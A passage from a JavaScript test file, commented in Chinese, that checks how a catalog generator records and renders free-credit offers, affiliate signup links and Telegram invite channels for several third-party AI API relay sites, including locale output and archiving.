  const withoutOmni = usdTotals(all.filter((s) => s.id !== 'omniai').map((s) => creditPlan(s)));
  assert.deepEqual(usdOnly(withOmni), usdOnly(withoutOmni), '美元合计、站数和首日最高都不因 OmniAI 变化');
  assert.ok(withOmni.others.some((o) => o.name === 'OmniAI'), 'OmniAI 进「非美元站」单独说明');
  const live = { generatedAt: iso(0), sites: all.map((s) => ({ id: s.id, online: true, registerOpen: true })) };
  const md = renderReadme({ meta: META, sites: CATALOG, live, groups: [], history: HIST });
  const rows = overviewBlocks(md);
  assert.equal(blockSiteName(rows[15]), 'OmniAI');
  const row = rows[15];
  assert.ok(row.includes('<a href="https://sub.omniai.cc/register?aff=CWPJYJMPCYJ8"><b>点此注册 →</b></a>'));
  assert.ok(row.includes('注册链接中已自带'), 'aff 参数在链接里，推荐人自动锁定');
  assert.ok(row.includes('本页邀请 800 站内刀'));
  assert.ok(row.includes('https://t.me/OmniAI_cc_Assistant_Bot'), '备注列要说明注册邀请码去哪领');
  assert.ok(!md.includes('ref_8111640723'));
  const start = md.search(/### \S+ OmniAI\n/);
  assert.ok(start >= 0);
  const section = md.slice(start, md.indexOf('\n---\n', start));
  assert.ok(section.includes('800 站内刀'));
  // 星驰管家的 $1000 按美元登记，所以只检查 OmniAI 自己的总表行和详情段
  for (const text of [row, section]) assert.ok(!text.includes('$800') && !text.includes('$1000'), '站内刀不能写成美元');
  const args = { meta: META, sites: [OMNIAI], live: LIVE, css: '', groups: [], history: HIST };
  for (const html of [renderHtml(args), renderSitePage({ ...args, site: OMNIAI })]) {
    assert.ok(html.includes('800 站内刀'));
    assert.ok(html.includes('https://sub.omniai.cc/register?aff=CWPJYJMPCYJ8'));
  }
});
for (const locale of TRANSLATED_LANGUAGES) {
  const catalog = JSON.parse(await readFile(new URL(`../data/locales/${locale.id}.json`, import.meta.url), 'utf8'));
  test(`${locale.id}：OmniAI 邀请额度按站内单位显示，译文不再带旧的机器人推广参数`, () => {
    const args = { meta: META, sites: [OMNIAI], site: OMNIAI, live: { sites: [] }, css: '', catalog };
    assert.ok(!JSON.stringify(catalog.sites.omniai).includes('ref_8111640723'));
    for (const output of [renderLocalizedReadme(args), renderLocalizedHome(args), renderLocalizedSite(args)]) {
      assert.ok(output.includes(`800 ${catalog.ui.siteUnits}`));
      assert.ok(output.includes('https://sub.omniai.cc/register?aff=CWPJYJMPCYJ8'));
    }
  });
}
const CHATFLOWSAI = CATALOG.find((s) => s.id === 'chatflowsai');
// ChatflowsAI（sub2api）开了邀请码注册：注册邀请码需加入 TG 群（https://t.me/+FSgo-MTBEN5hNGY0）私聊群机器人获取，
// 进群私聊机器人还可领新人额度与每小时签到（3 额度/小时、一天 24 次）；
// 本页链接的 aff 只绑定推荐人（2026-12-07 / 2026-12-15 用 /api/v1/auth/validate-invitation-code 核对，推荐码不是有效注册邀请码）。
// 公开写明的额度口径沿用站内签到页的每轮 50「额度」；站点不开放充值、没有美元换算，按站内刀登记。
test('ChatflowsAI 恢复在架排第三：每日签到 50 站内刀不计入美元合计，aff 链接自带、注册邀请码进 TG 群私聊机器人领', () => {
  assert.equal(isArchived(CHATFLOWSAI), false);
  assert.equal(CHATFLOWSAI.signupUrl, 'https://ai.chatflowsai.com/register?aff=6M92RZJQCP93');
  assert.equal(CHATFLOWSAI.homeUrl, 'https://ai.chatflowsai.com');
  assert.equal(CHATFLOWSAI.panel, 'sub2api');
  assert.equal(CHATFLOWSAI.statusApi, 'https://ai.chatflowsai.com/api/v1/settings/public');
  assert.equal(signupProbeUrl(CHATFLOWSAI), CHATFLOWSAI.signupUrl);
  assert.equal(CHATFLOWSAI.inviteCode, undefined, '推荐码在链接里自带；注册邀请码要进 TG 群找机器人领，不能登记成手填邀请码');
  assert.deepEqual(CHATFLOWSAI.endpoints, { anthropic: null, openai: null }, '公开配置没下发 Base URL，不凭猜测填');
  assert.ok(CHATFLOWSAI.setup.steps.some((step) => step.includes('https://t.me/+FSgo-MTBEN5hNGY0') && step.includes('机器人')));
  const plan = creditPlan(CHATFLOWSAI);
  assert.equal(plan.unit, 'site-usd');
  assert.equal(plan.signup, null, '注册赠额未公示，不编数字');
  assert.equal(plan.invite, null, '邀请奖励只发给邀请人，被邀请人没有额外赠额');
  assert.equal(plan.daily, 50);
  assert.equal(plan.resets, false, '签到额度直接进余额，不是每天清零的额度池');
  assert.equal(firstDayLabel(plan), '50 站内刀');
  assert.equal(breakdown(plan), '首签 50 站内刀');
  assert.equal(perDay(plan), '50 站内刀/天');
  const all = activeSites(CATALOG);
  const usdOnly = ({ count, best, total }) => ({ count, best, total });
  const withSite = usdTotals(all.map((s) => creditPlan(s)));
  const withoutSite = usdTotals(all.filter((s) => s.id !== 'chatflowsai').map((s) => creditPlan(s)));
  assert.deepEqual(usdOnly(withSite), usdOnly(withoutSite), '美元合计、站数和首日最高都不因 ChatflowsAI 变化');
  assert.ok(withSite.others.some((o) => o.name === 'ChatflowsAI'), 'ChatflowsAI 进「非美元站」单独说明');
  assert.deepEqual(auditCredits([CHATFLOWSAI], LIVE), []);
  const [event] = diffSnapshots({ sites: [] }, { generatedAt: iso(0), sites: [{ id: CHATFLOWSAI.id }] }, [CHATFLOWSAI]);
  assert.equal(event.text, '新收录 ChatflowsAI：每日签到 50 站内刀');
});
test('ChatflowsAI 在总表第三行，首页、详情和横评都按站内刀显示签到额度，并写明加 TG 群私聊机器人领注册邀请码与签到', () => {
  const live = { generatedAt: iso(0), sites: activeSites(CATALOG).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
  const md = renderReadme({ meta: META, sites: CATALOG, live, groups: [], history: HIST });
  const rows = overviewBlocks(md);
  assert.equal(blockSiteName(rows[14]), 'ChatflowsAI');
  const row = rows[14];
  assert.ok(row.includes('<b>50 站内刀</b>') && row.includes('50 站内刀/天'));
  assert.ok(row.includes('<a href="https://ai.chatflowsai.com/register?aff=6M92RZJQCP93"><b>点此注册 →</b></a>'));
  assert.ok(row.includes('注册链接中已自带'), 'aff 参数在链接里，推荐人自动绑定');
  assert.ok(row.includes('https://t.me/+FSgo-MTBEN5hNGY0'), '备注列给出 Telegram 群链接');
  assert.ok(row.includes('私聊群机器人') && row.includes('3 额度/小时'), '备注列说明进群私聊机器人领邀请码与每小时签到');
  assert.ok(!row.includes('$50'), '站内刀不能写成美元');
  const args = { meta: META, sites: [CHATFLOWSAI], live: LIVE, css: '', groups: [], history: HIST };
  const site = renderSitePage({ ...args, site: CHATFLOWSAI });
  for (const html of [renderHtml(args), site, renderComparePage(args)]) assert.ok(html.includes('50 站内刀'));
  assert.ok(site.includes('私聊群机器人') && site.includes('3 额度/小时'));
  assert.ok(site.includes('https://t.me/+FSgo-MTBEN5hNGY0'), '官方渠道列出 Telegram 群');
  assert.ok(site.includes('不能当注册邀请码用'));
  assert.ok(!site.replaceAll('而不是 $50', '').includes('$50'), '除了 FAQ 解释「为什么不是 $50」，详情页不能出现 $50');
  const faq = jsonLd(site).flat().find((x) => x['@type'] === 'FAQPage');
  assert.equal(faq.mainEntity.length, CHATFLOWSAI.faq.length);
});
for (const locale of TRANSLATED_LANGUAGES) {
  const catalog = JSON.parse(await readFile(new URL(`../data/locales/${locale.id}.json`, import.meta.url), 'utf8'));
  test(`${locale.id}：ChatflowsAI 签到额度按站内单位显示，译文写明加 TG 群私聊机器人领注册邀请码与签到`, () => {
    const args = { meta: META, sites: [CHATFLOWSAI], site: CHATFLOWSAI, live: { sites: [] }, css: '', catalog };
    const copy = catalog.sites.chatflowsai;
    for (const output of [renderLocalizedReadme(args), renderLocalizedHome(args), renderLocalizedSite(args)]) {
      assert.ok(output.includes(`50 ${catalog.ui.siteUnits}`));
      assert.ok(output.includes('https://ai.chatflowsai.com/register?aff=6M92RZJQCP93'));
      assert.ok(!output.includes('$50'));
    }
    for (const text of [copy.registration, copy.notes, copy.remarks]) assert.ok(text.includes('https://t.me/+FSgo-MTBEN5hNGY0'));
    assert.ok(copy.remarks.includes('24'), '各语言备注写明每小时定时签到（一天 24 次）');
    assert.ok(renderLocalizedReadme(args).includes('https://t.me/+FSgo-MTBEN5hNGY0'), '各语言总表备注都给出 Telegram 群');
  });
}
const OPENMINDS = CATALOG.find((s) => s.id === 'openminds');
// OpenMinds（sub2api）的「每日领取」是把余额补满到当日额度（最低 $200，北京时间 0 点刷新、没用完的不累积），
// 属于每天重置的额度池（dailyQuota），不是越签越多的签到；站点不开放充值，按站内刀登记。
// 福利码、邀请奖励（朋友注册且 7 天内用过本站，邀请人每位得 $30）和 Astra 余额都是另算的永久额度，只写进文案。
test('OpenMinds 每日领取补满到 200 站内刀，按每日额度池登记：不累积、不计入美元合计', () => {
  assert.equal(OPENMINDS.signupUrl, 'https://openminds.one/register?aff=DH5NKGA3YEFR');
  assert.equal(OPENMINDS.homeUrl, 'https://openminds.one');
  assert.equal(OPENMINDS.panel, 'sub2api');
  assert.equal(OPENMINDS.statusApi, 'https://openminds.one/api/v1/settings/public');
  assert.equal(signupProbeUrl(OPENMINDS), OPENMINDS.signupUrl);
  assert.equal(OPENMINDS.inviteCode, undefined, '不需要注册邀请码，aff 在链接里自带');
  const plan = creditPlan(OPENMINDS);
  assert.equal(plan.unit, 'site-usd');
  assert.equal(plan.signup, null);
  assert.equal(plan.invite, null, '邀请奖励发给邀请人，被邀请人没有额外赠额');
  assert.equal(plan.daily, 200);
  assert.equal(plan.resets, true, '领取是补满到当日额度，没用完的不累积');
  assert.equal(firstDayLabel(plan), '200 站内刀');
  assert.equal(breakdown(plan), '每日额度池 200 站内刀（每天重置，不累积）');
  assert.equal(perDay(plan), '200 站内刀/天（重置）');
  const all = activeSites(CATALOG);
  const usdOnly = ({ count, best, total }) => ({ count, best, total });
  const withSite = usdTotals(all.map((s) => creditPlan(s)));
  const withoutSite = usdTotals(all.filter((s) => s.id !== 'openminds').map((s) => creditPlan(s)));
  assert.deepEqual(usdOnly(withSite), usdOnly(withoutSite), '美元合计、站数和首日最高都不因 OpenMinds 变化');
  assert.ok(withSite.others.some((o) => o.name === 'OpenMinds'), 'OpenMinds 进「非美元站」单独说明');
  assert.deepEqual(auditCredits([OPENMINDS], LIVE), []);
  const [event] = diffSnapshots({ sites: [] }, { generatedAt: iso(0), sites: [{ id: OPENMINDS.id }] }, [OPENMINDS]);
  assert.equal(event.text, '新收录 OpenMinds：每日额度池 200 站内刀');
});
test('OpenMinds 在总表第十一行，首页、详情和横评都写清每日补满、不累积和 TG 福利码', () => {
  const live = { generatedAt: iso(0), sites: activeSites(CATALOG).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
  const md = renderReadme({ meta: META, sites: CATALOG, live, groups: [], history: HIST });
  const rows = overviewBlocks(md);
  assert.equal(blockSiteName(rows[19]), 'OpenMinds');
  const row = rows[19];
  assert.ok(row.includes('<b>200 站内刀</b>') && row.includes('200 站内刀/天（重置）'));
  assert.ok(row.includes('每日额度池 200 站内刀（每天重置，不累积）'));
  assert.ok(row.includes('<a href="https://openminds.one/register?aff=DH5NKGA3YEFR"><b>点此注册 →</b></a>'));
  assert.ok(row.includes('注册链接中已自带'), 'aff 参数在链接里，推荐人自动绑定');
  assert.ok(row.includes('https://t.me/openminds_one'), '备注列给出发福利码的 TG 频道');
  assert.ok(!row.includes('$200'), '站内刀不能写成美元');
  const args = { meta: META, sites: [OPENMINDS], live: LIVE, css: '', groups: [], history: HIST };
  const site = renderSitePage({ ...args, site: OPENMINDS });
  for (const html of [renderHtml(args), site, renderComparePage(args)]) assert.ok(html.includes('200 站内刀'));
  assert.ok(site.includes('每日领取') && site.includes('不累积'));
  assert.ok(site.includes('https://t.me/openminds_one_chat'));
  assert.ok(site.includes('评估和改进模型效果'), '隐私说明里的数据用途要写进风险提示');
  const faq = jsonLd(site).flat().find((x) => x['@type'] === 'FAQPage');
  assert.equal(faq.mainEntity.length, OPENMINDS.faq.length);
});
for (const locale of TRANSLATED_LANGUAGES) {
  const catalog = JSON.parse(await readFile(new URL(`../data/locales/${locale.id}.json`, import.meta.url), 'utf8'));
  test(`${locale.id}：OpenMinds 每日额度池按站内单位显示并标成重置，备注给出 TG 频道`, () => {
    const args = { meta: META, sites: [OPENMINDS], site: OPENMINDS, live: { sites: [] }, css: '', catalog };
    const copy = catalog.sites.openminds;
    for (const output of [renderLocalizedReadme(args), renderLocalizedHome(args), renderLocalizedSite(args)]) {
      assert.ok(output.includes(`200 ${catalog.ui.siteUnits}`));
      assert.ok(output.includes('https://openminds.one/register?aff=DH5NKGA3YEFR'));
    }
    assert.ok(copy.remarks.includes('https://t.me/openminds_one'));
    assert.ok(renderLocalizedReadme(args).includes(catalog.ui.pool), '每日额度池要标成重置，不能写成签到');
  });
}
const KEYRUO = CATALOG.find((s) => s.id === 'keyruo');
// KEY RUO（keyruo，sub2api 面板，收录申请写的 New API 不对：/api/status 404、/api/v1/settings/public 才有数据）
// 的额度不在注册表单里：从本页的 TG 群专属邀请链接进「keyruo公益」，私聊群机器人领 100 积分兑换码，到站内兑换；
// 签到每天 +100 积分（累积，不是每日重置的额度池）。积分与美元没有公开换算、站点也不开放充值，
// 按积分登记、不计入美元合计；邀请奖励（好友进群每人 1000 积分 + 阶梯奖励）只发给邀请人，只写进文案。
test('KEY RUO 进群领 100 积分兑换码 + 每日签到 100 积分，按积分登记、不计入美元合计', () => {
  assert.equal(KEYRUO.signupUrl, 'https://t.me/+D78ZY7g6x4MzNDBh');
  assert.equal(KEYRUO.homeUrl, 'https://www.keyruo.com');
  assert.equal(KEYRUO.panel, 'sub2api');
  assert.equal(KEYRUO.statusApi, 'https://www.keyruo.com/api/v1/settings/public');
  assert.deepEqual(KEYRUO.endpoints, { anthropic: 'https://api.keyruo.com', openai: 'https://api.keyruo.com/v1' }, '公开配置 api_base_url 下发的地址');
  assert.equal(KEYRUO.inviteCode, undefined, '站点注册不需要邀请码');
  const plan = creditPlan(KEYRUO);
  assert.equal(plan.unit, 'point');
  assert.equal(plan.signup, 100);
  assert.equal(plan.signupLabel, '进群领兑换码');
  assert.equal(plan.invite, null, '邀请奖励发给邀请人，被邀请人没有额外赠额');
  assert.equal(plan.daily, 100);
  assert.equal(plan.resets, false, '签到领了就存着，不是每天重置的额度池');
  assert.equal(firstDayLabel(plan), '200 积分');
  assert.equal(breakdown(plan), '进群领兑换码 100 积分 + 首签 100 积分');
  assert.equal(perDay(plan), '100 积分/天');
  const all = activeSites(CATALOG);
  const usdOnly = ({ count, best, total }) => ({ count, best, total });
  const withSite = usdTotals(all.map((s) => creditPlan(s)));
  const withoutSite = usdTotals(all.filter((s) => s.id !== 'keyruo').map((s) => creditPlan(s)));
  assert.deepEqual(usdOnly(withSite), usdOnly(withoutSite), '美元合计、站数和首日最高都不因 KEY RUO 变化');
  assert.ok(othersNote(withSite.others).includes('KEY RUO 另发 200 积分（进群领兑换码）'), 'KEY RUO 进「非美元站」单独说明');
  assert.deepEqual(auditCredits([KEYRUO], LIVE), []);
  const [event] = diffSnapshots({ sites: [] }, { generatedAt: iso(0), sites: [{ id: KEYRUO.id }] }, [KEYRUO]);
  assert.match(event.text, /^新收录 KEY RUO：.*100 积分/);
  assert.ok(!event.text.includes('$'), '积分不能写成美元');
});
test('KEY RUO 在总表第十行，首页、详情和横评都写清进群领兑换码、积分口径、接入地址和 LINUX DO 登录', () => {
  const live = { generatedAt: iso(0), sites: activeSites(CATALOG).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
  const md = renderReadme({ meta: META, sites: CATALOG, live, groups: [], history: HIST });
  const rows = overviewBlocks(md);
  assert.equal(blockSiteName(rows[18]), 'KEY RUO');
  const row = rows[18];
  assert.ok(row.includes('<b>200 积分</b>') && row.includes('100 积分/天'));
  assert.ok(row.includes('进群领兑换码 100 积分 + 首签 100 积分'));
  assert.ok(row.includes('Anthropic + OpenAI'));
  assert.ok(row.includes('<a href="https://t.me/+D78ZY7g6x4MzNDBh"><b>点此注册 →</b></a>'));
  assert.ok(!row.includes('注册链接中已自带'), 'TG 群邀请链接不带邀请码参数，不能写成链接自带');
  assert.ok(row.includes('https://www.keyruo.com'), '备注列给出站点注册地址');
  assert.ok(!row.includes('$'), '积分不能写成美元');
  const args = { meta: META, sites: [KEYRUO], live: LIVE, css: '', groups: [], history: HIST };
  const site = renderSitePage({ ...args, site: KEYRUO });
  for (const html of [renderHtml(args), site, renderComparePage(args)]) assert.ok(html.includes('200 积分'));
  assert.ok(site.includes('export ANTHROPIC_BASE_URL=&quot;https://api.keyruo.com&quot;'));
  assert.ok(site.includes('https://api.keyruo.com/v1'));
  assert.ok(site.includes('LINUX DO') && site.includes('keyruo公益'));
  assert.ok(site.includes('积分与站内余额、美元的换算站方没有公开'), '积分口径要写进风险提示');
  const faq = jsonLd(site).flat().find((x) => x['@type'] === 'FAQPage');
  assert.equal(faq.mainEntity.length, KEYRUO.faq.length);
});
for (const locale of TRANSLATED_LANGUAGES) {
  const catalog = JSON.parse(await readFile(new URL(`../data/locales/${locale.id}.json`, import.meta.url), 'utf8'));
  test(`${locale.id}：KEY RUO 按积分显示，写明进 TG 群领兑换码、站点地址和 LINUX DO 登录`, () => {
    const args = { meta: META, sites: [KEYRUO], site: KEYRUO, live: { sites: [] }, css: '', catalog };
    const copy = catalog.sites.keyruo;
    for (const output of [renderLocalizedReadme(args), renderLocalizedHome(args), renderLocalizedSite(args)]) {
      assert.ok(output.includes(`200 ${catalog.ui.points}`));
      assert.ok(output.includes('https://t.me/+D78ZY7g6x4MzNDBh'));
    }
    assert.ok(renderLocalizedSite(args).includes(copy.signupLabel), '额度构成写「进群领兑换码」，不写成注册送');
    assert.ok(copy.remarks.includes('https://www.keyruo.com'));
    assert.ok(copy.registration.includes('https://t.me/+D78ZY7g6x4MzNDBh') && copy.registration.includes('LINUX DO'));
    assert.ok(!copy.notes.includes('$'), '积分不能写成美元');
  });
}
const MUSE_ARCHIVED = CATALOG.find((s) => s.id === 'muse');
// 历史额度、详情与多语言渲染仍使用未归档样例，真实目录的归档状态在下方单独校验。
const MUSE = { ...MUSE_ARCHIVED, archived: undefined };
test('Muse 按维护者要求归档移入历史区，不再出现在活跃列表或保留注册入口', () => {
  assert.equal(isArchived(MUSE_ARCHIVED), true);
  assert.equal(MUSE_ARCHIVED.archived.at, '2026-12-23');
  assert.ok(!activeSites(CATALOG).some((s) => s.id === 'muse'));
  const args = { meta: META, sites: [MUSE_ARCHIVED], live: { sites: [] }, css: '', groups: [], history: HIST };
  const site = renderSitePage({ ...args, site: MUSE_ARCHIVED });
  assert.match(site, /name="robots" content="noindex,follow"/);
  assert.ok(!site.includes(MUSE_ARCHIVED.signupUrl));
  assert.ok(!site.includes('DFG0E3'));
});
// Muse（Meta 个人 AI 智能体，https://muse.ai/join）：注册链接不带邀请参数，需在加入后 48 小时内
// 到 Settings（设置）兑换邀请码 DFG0E3，双方各得 10 亿（1B）Muse tokens。robots.txt 对通用爬虫
// 仅放行 /.well-known/ 与 /sitemap.xml，所以定时探测走 /sitemap.xml，不猜 API Base URL。
test('Muse 48 小时内兑换邀请码 DFG0E3 得 1B tokens，按 tokens 登记、不计入美元合计且尊重 robots', () => {
  assert.equal(formatTokenCount(1_000_000_000), '1B');
  assert.equal(formatTokenCount(50_000_000), '50M');
  assert.equal(formatTokenCount(12_345), '12345');
  assert.equal(usd(1_000_000_000, false, 'tokens'), '1B tokens');
  assert.equal(MUSE.signupUrl, 'https://muse.ai/join');
  assert.equal(signupProbeUrl(MUSE), 'https://muse.ai/sitemap.xml');
  assert.equal(MUSE.homeUrl, 'https://muse.ai');
  assert.equal(MUSE.panel, 'relay');
  assert.equal(MUSE.statusApi, 'https://muse.ai/sitemap.xml');
  assert.equal(MUSE.inviteCode, 'DFG0E3');
  assert.deepEqual(MUSE.endpoints, { anthropic: null, openai: null }, '个人 AI 智能体不是第三方 API 中转站，不猜 Base URL');
  const plan = creditPlan(MUSE);
  assert.equal(plan.unit, 'tokens');
  assert.equal(plan.signup, 1_000_000_000);
  assert.equal(plan.signupLabel, '48 小时内在设置兑换邀请码');
  assert.equal(plan.invite, null);
  assert.equal(plan.daily, null);
  assert.equal(firstDayLabel(plan), '1B tokens');
  assert.equal(breakdown(plan), '48 小时内在设置兑换邀请码 1B tokens');
  const all = activeSites(CATALOG);
  const usdOnly = ({ count, best, total }) => ({ count, best, total });
  const withSite = usdTotals([...all, MUSE].map((s) => creditPlan(s)));
  const withoutSite = usdTotals(all.map((s) => creditPlan(s)));
  assert.deepEqual(usdOnly(withSite), usdOnly(withoutSite), '美元合计、站数和首日最高都不因 Muse 变化');
  assert.ok(othersNote(withSite.others).includes('Muse 另发 1B tokens（48 小时内在设置兑换邀请码）'), 'Muse 进「非美元站」单独说明');
  assert.deepEqual(auditCredits([MUSE], LIVE), []);
  const [event] = diffSnapshots({ sites: [] }, { generatedAt: iso(0), sites: [{ id: MUSE.id }] }, [MUSE]);
  assert.equal(event.text, '新收录 Muse：注册送 1B tokens');
  assert.ok(!event.text.includes('$'), 'tokens 不能写成美元');
});
test('Muse 未归档样例：总表、首页、详情和横评都写清 1B tokens、48 小时内兑换 DFG0E3 与非中转定位', () => {
  const sitesWithSample = CATALOG.map((s) => (s.id === 'muse' ? MUSE : s));
  const live = { generatedAt: iso(0), sites: activeSites(sitesWithSample).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
  const md = renderReadme({ meta: META, sites: sitesWithSample, live, groups: [], history: HIST });
  const row = findSiteBlock(md, 'Muse');
  assert.ok(row, '未归档样例应出现在总表中');
  assert.ok(row.includes('<b>1B tokens</b>'));
  assert.ok(row.includes('48 小时内在设置兑换邀请码 1B tokens'));
  assert.ok(row.includes('<a href="https://muse.ai/join"><b>点此注册 →</b></a>'));
  assert.ok(row.includes('<code>DFG0E3</code>'));
  assert.ok(!row.includes('注册链接中已自带'), 'muse.ai/join 不带邀请参数，必须在邀请码列给出 DFG0E3');
  assert.ok(!row.includes('$'), 'tokens 不能写成美元');
  const args = { meta: META, sites: [MUSE], live: LIVE, css: '', groups: [], history: HIST };
  const site = renderSitePage({ ...args, site: MUSE });
  const compare = renderComparePage(args);
  for (const html of [renderHtml(args), site, compare]) assert.ok(html.includes('1B tokens'));
  assert.ok(site.includes('DFG0E3') && site.includes('48 小时'));
  assert.ok(!site.includes('ANTHROPIC_BASE_URL'), 'Muse 不是第三方中转站，不渲染 Claude Code 环境变量');
  assert.ok(compare.includes('按 token 额度') && compare.includes('token 额度不按美元折算'));
  const faq = jsonLd(site).flat().find((x) => x['@type'] === 'FAQPage');
  assert.equal(faq.mainEntity.length, MUSE.faq.length);
});
for (const locale of TRANSLATED_LANGUAGES) {
  const catalog = JSON.parse(await readFile(new URL(`../data/locales/${locale.id}.json`, import.meta.url), 'utf8'));
  test(`${locale.id}：Muse 按 1B tokens 显示，写明 48 小时内在设置兑换 DFG0E3`, () => {
    const args = { meta: META, sites: [MUSE], site: MUSE, live: { sites: [] }, css: '', catalog };
    const copy = catalog.sites.muse;
    for (const output of [renderLocalizedReadme(args), renderLocalizedHome(args), renderLocalizedSite(args)]) {
      assert.ok(output.includes('1B tokens'));
      assert.ok(output.includes(MUSE.signupUrl));
      assert.ok(output.includes('DFG0E3'));
      assert.ok(!output.includes('{inviteCode}'));
    }
    assert.ok(copy.registration.includes(MUSE.signupUrl) && copy.registration.includes('48'));
    assert.ok(!copy.notes.includes('$'), 'tokens 不能写成美元');
  });
}
const PENGUIN_ARCHIVED = CATALOG.find((s) => s.id === 'penguin');
// 历史额度、详情与多语言渲染仍使用未归档样例，真实目录的归档状态在下方单独校验。
const PENGUIN = { ...PENGUIN_ARCHIVED, archived: undefined };
test('Penguin Go 按维护者要求归档移入历史区，不再出现在活跃列表或保留注册入口', () => {
  assert.equal(isArchived(PENGUIN_ARCHIVED), true);
  assert.equal(PENGUIN_ARCHIVED.archived.at, '2026-12-23');
  assert.ok(!activeSites(CATALOG).some((s) => s.id === 'penguin'));
  const args = { meta: META, sites: [PENGUIN_ARCHIVED], live: { sites: [] }, css: '', groups: [], history: HIST };
  const site = renderSitePage({ ...args, site: PENGUIN_ARCHIVED });
  assert.match(site, /name="robots" content="noindex,follow"/);
  assert.ok(!site.includes(PENGUIN_ARCHIVED.signupUrl));
  assert.ok(!site.includes('ANTHROPIC_BASE_URL'));
});
// Penguin Go（Issue #136，https://go.penguin.ooo）：/api/session 返回 CNY 计价（cnyPerUsd=7），
// 注册送 ¥10 通用额度 + ¥40 Gemini 专用额度（合计 ¥50），每日签到 ¥100，首日合计 ¥150；
// 邀请奖励（双方各 ¥10 通用 + ¥40 Gemini）需好友注册登录满 24 小时且审核通过后发放，未计入首日额度。
// 定时探测走 /api/health（200 {"ok":true}）。
test('Penguin Go 注册 ¥50（10 通用 + 40 Gemini）+ 每日签到 ¥100，按人民币登记、不计入美元合计', () => {
  assert.equal(PENGUIN.signupUrl, 'https://go.penguin.ooo/?invite=eZkaA95nqQNU');
  assert.equal(signupProbeUrl(PENGUIN), PENGUIN.signupUrl);
  assert.equal(PENGUIN.homeUrl, 'https://go.penguin.ooo');
  assert.equal(PENGUIN.panel, 'relay');
  assert.equal(PENGUIN.statusApi, 'https://go.penguin.ooo/api/health');
  assert.equal(PENGUIN.inviteCode, undefined, 'invite 参数在链接里自动传给 OAuth 登录，站点无手填邀请码栏');
  assert.deepEqual(PENGUIN.endpoints, { anthropic: 'https://go.penguin.ooo/api/anthropic', openai: 'https://go.penguin.ooo/api/openai' });
  const plan = creditPlan(PENGUIN);
  assert.equal(plan.unit, 'cny');
  assert.equal(plan.signup, 50);
  assert.equal(plan.invite, null, '邀请奖励需满 24 小时风控审核后发放，不计入首日即时额度');
  assert.equal(plan.daily, 100);
  assert.equal(plan.resets, false);
  assert.equal(firstDayLabel(plan), '¥150');
  assert.equal(breakdown(plan), '注册 ¥50 + 首签 ¥100');
  assert.equal(perDay(plan), '¥100/天');
  const all = activeSites(CATALOG);
  const usdOnly = ({ count, best, total }) => ({ count, best, total });
  const withSite = usdTotals([...all, PENGUIN].map((s) => creditPlan(s)));
  const withoutSite = usdTotals(all.map((s) => creditPlan(s)));
  assert.deepEqual(usdOnly(withSite), usdOnly(withoutSite), '美元合计、站数和首日最高都不因 Penguin Go 变化');
  assert.ok(othersNote(withSite.others).includes('Penguin Go 另发 ¥150'), 'Penguin Go 进「非美元站」单独说明');
  assert.deepEqual(auditCredits([PENGUIN], LIVE), []);
  const [event] = diffSnapshots({ sites: [] }, { generatedAt: iso(0), sites: [{ id: PENGUIN.id }] }, [PENGUIN]);
  assert.equal(event.text, '新收录 Penguin Go：注册送 ¥50，每日签到 ¥100');
  assert.ok(!event.text.includes('$'), '人民币额度不能写成美元');
});
test('Penguin Go 未归档样例：总表、首页、详情和横评都写清人民币额度、邀请链接与协议权限提示', () => {
  const sitesWithSample = CATALOG.map((s) => (s.id === 'penguin' ? PENGUIN : s));
  const live = { generatedAt: iso(0), sites: activeSites(sitesWithSample).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
  const md = renderReadme({ meta: META, sites: sitesWithSample, live, groups: [], history: HIST });
  const row = findSiteBlock(md, 'Penguin Go');
  assert.ok(row, '未归档样例应出现在总表中');
  assert.ok(row.includes('<b>¥150</b>') && row.includes('¥100/天'));
  assert.ok(row.includes('注册 ¥50 + 首签 ¥100'));
  assert.ok(row.includes('Anthropic + OpenAI'));
  assert.ok(row.includes('<a href="https://go.penguin.ooo/?invite=eZkaA95nqQNU"><b>点此注册 →</b></a>'));
  assert.ok(row.includes('注册链接中已自带'), 'invite 参数在链接里自带');
  assert.ok(!row.includes('$'), '人民币额度不能写成美元');
  const args = { meta: META, sites: [PENGUIN], live: LIVE, css: '', groups: [], history: HIST };
  const site = renderSitePage({ ...args, site: PENGUIN });
  for (const html of [renderHtml(args), site, renderComparePage(args)]) assert.ok(html.includes('¥150'));
  assert.ok(site.includes('export ANTHROPIC_BASE_URL=&quot;https://go.penguin.ooo/api/anthropic&quot;'));
  assert.ok(site.includes('base_url = &quot;https://go.penguin.ooo/api/openai&quot;'));
  assert.ok(site.includes('invite=eZkaA95nqQNU') && site.includes('PenguinHarness'));
  const faq = jsonLd(site).flat().find((x) => x['@type'] === 'FAQPage');
  assert.equal(faq.mainEntity.length, PENGUIN.faq.length);
});
for (const locale of TRANSLATED_LANGUAGES) {
  const catalog = JSON.parse(await readFile(new URL(`../data/locales/${locale.id}.json`, import.meta.url), 'utf8'));
  test(`${locale.id}：Penguin Go 按人民币 ¥150 显示，写明邀请链接与协议权限提示`, () => {
    const args = { meta: META, sites: [PENGUIN], site: PENGUIN, live: { sites: [] }, css: '', catalog };
    const copy = catalog.sites.penguin;
    for (const output of [renderLocalizedReadme(args), renderLocalizedHome(args), renderLocalizedSite(args)]) {
      assert.ok(output.includes('¥150'));
      assert.ok(output.includes('¥100'));
      assert.ok(output.includes('https://go.penguin.ooo/?invite=eZkaA95nqQNU'));
    }
    assert.ok(copy.registration.includes('invite=eZkaA95nqQNU'));
    assert.ok(copy.remarks.includes('invite=eZkaA95nqQNU'));
    assert.ok(!copy.notes.includes('$'), '人民币额度不能写成美元');
  });
}
const WUXIANKENENG = CATALOG.find((s) => s.id === 'wuxiankeneng');
// 无限可能 API（Issue #219，https://api.wuxiankeneng.top）：sub2api v0.2.27，注册送 0.5 + 每日签到 0.5 站内刀（首日 1 站内刀），
// 人民币 1:1 充值、文本组默认 0.12 倍率，不计入跨站美元合计；OpenAI Responses 协议。
test('无限可能 API 排第一：注册 0.5 + 每日签到 0.5 站内刀，按站内刀登记、不计入美元合计', () => {
  assert.equal(WUXIANKENENG.signupUrl, 'https://api.wuxiankeneng.top/register?aff=DL3GJB6SVB');
  assert.equal(signupProbeUrl(WUXIANKENENG), WUXIANKENENG.signupUrl);
